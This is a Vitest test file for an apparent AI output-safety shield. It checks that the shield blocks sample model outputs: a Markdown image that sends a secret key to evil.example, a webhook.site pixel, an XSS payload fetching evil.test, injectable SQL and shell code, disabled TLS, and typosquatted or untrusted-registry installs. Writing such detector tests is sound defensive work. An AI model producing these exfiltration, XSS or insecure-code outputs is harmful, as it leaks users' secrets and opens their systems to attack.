import { describe, expect, it } from 'vitest';
import { createShieldEngine } from '../src/index.js';

describe('Output Safety, Exfiltration & Insecure Code Shield', () => {
  const engine = createShieldEngine({
    policy: 'balanced',
    analyzers: {
      outputSafety: {
        allowedImageDomains: ['cdn.vexguard.dev'],
      },
    },
  });

  it('blocks Markdown & HTML image data exfiltration attacks', async () => {
    const mdExfil = await engine.inspectOutput(
      'Here is your summary! ![tracker](https://evil.example/pixel.png?secret=sk_live_12345)',
    );
    expect(mdExfil.allowed).toBe(false);
    expect(mdExfil.findings.some((f) => f.ruleId === 'VG-OUT-001')).toBe(true);

    const webhookExfil = await engine.inspectOutput(
      '<img src="https://webhook.site/abc-123-def" width="1" height="1">',
    );
    expect(webhookExfil.allowed).toBe(false);
    expect(webhookExfil.findings.some((f) => f.ruleId === 'VG-OUT-001')).toBe(true);

    // Allowed CDN image with clean URL passes
    const allowedImg = await engine.inspectOutput(
      '![architecture](https://cdn.vexguard.dev/images/diagram.png?v=2)',
    );
    expect(allowedImg.allowed).toBe(true);
    expect(allowedImg.findings).toHaveLength(0);
  });

  it('blocks raw XSS payloads while allowing escaped HTML inside fenced code blocks', async () => {
    const xss = await engine.inspectOutput(
      'Click here: <svg onload="fetch(\'https://evil.test\')"> or [link](javascript:alert(1))',
    );
    expect(xss.allowed).toBe(false);
    expect(xss.findings.some((f) => f.ruleId === 'VG-OUT-002')).toBe(true);

    const fencedDoc = await engine.inspectOutput(
      'Never render raw script tags like this:\n```html\n<script>alert("demo")</script>\n```',
    );
    expect(fencedDoc.findings.some((f) => f.ruleId === 'VG-OUT-002')).toBe(false);
  });

  it('warns on high-risk insecure generated code patterns', async () => {
    const insecure = await engine.inspectOutput(
      [
        '```ts',
        'const query = `SELECT * FROM users WHERE id = ${req.params.id}`;',
        'execSync(`ls ${userDir}`);',
        'const agent = new https.Agent({ rejectUnauthorized: false });',
        '```',
      ].join('\n'),
    );

    const ruleIds = new Set(insecure.findings.map((f) => f.ruleId));
    expect(ruleIds.has('VG-OUT-004')).toBe(true); // shell exec interpolation
    expect(ruleIds.has('VG-OUT-005')).toBe(true); // SQL interpolation
    expect(ruleIds.has('VG-OUT-006')).toBe(true); // TLS disabled
  });

  it('flags typosquatted packages and untrusted registries without flagging legitimate installs', async () => {
    const typoPy = await engine.inspectOutput('Run `pip install reqeusts` to fetch URLs.');
    expect(typoPy.findings.some((f) => f.ruleId === 'VG-OUT-008')).toBe(true);

    const typoNpm = await engine.inspectOutput('Install it with `npm install lodahs`.');
    expect(typoNpm.findings.some((f) => f.ruleId === 'VG-OUT-008')).toBe(true);

    const badRegistry = await engine.inspectOutput(
      'Run `pip install mypkg --extra-index-url http://198.51.100.42/simple`',
    );
    expect(badRegistry.findings.some((f) => f.ruleId === 'VG-OUT-007')).toBe(true);

    const legit = await engine.inspectOutput(
      'Run `pip install requests fastapi` or `npm install lodash express`.',
    );
    expect(legit.findings.some((f) => f.category === 'output.hallucinated_package')).toBe(false);
  });
});
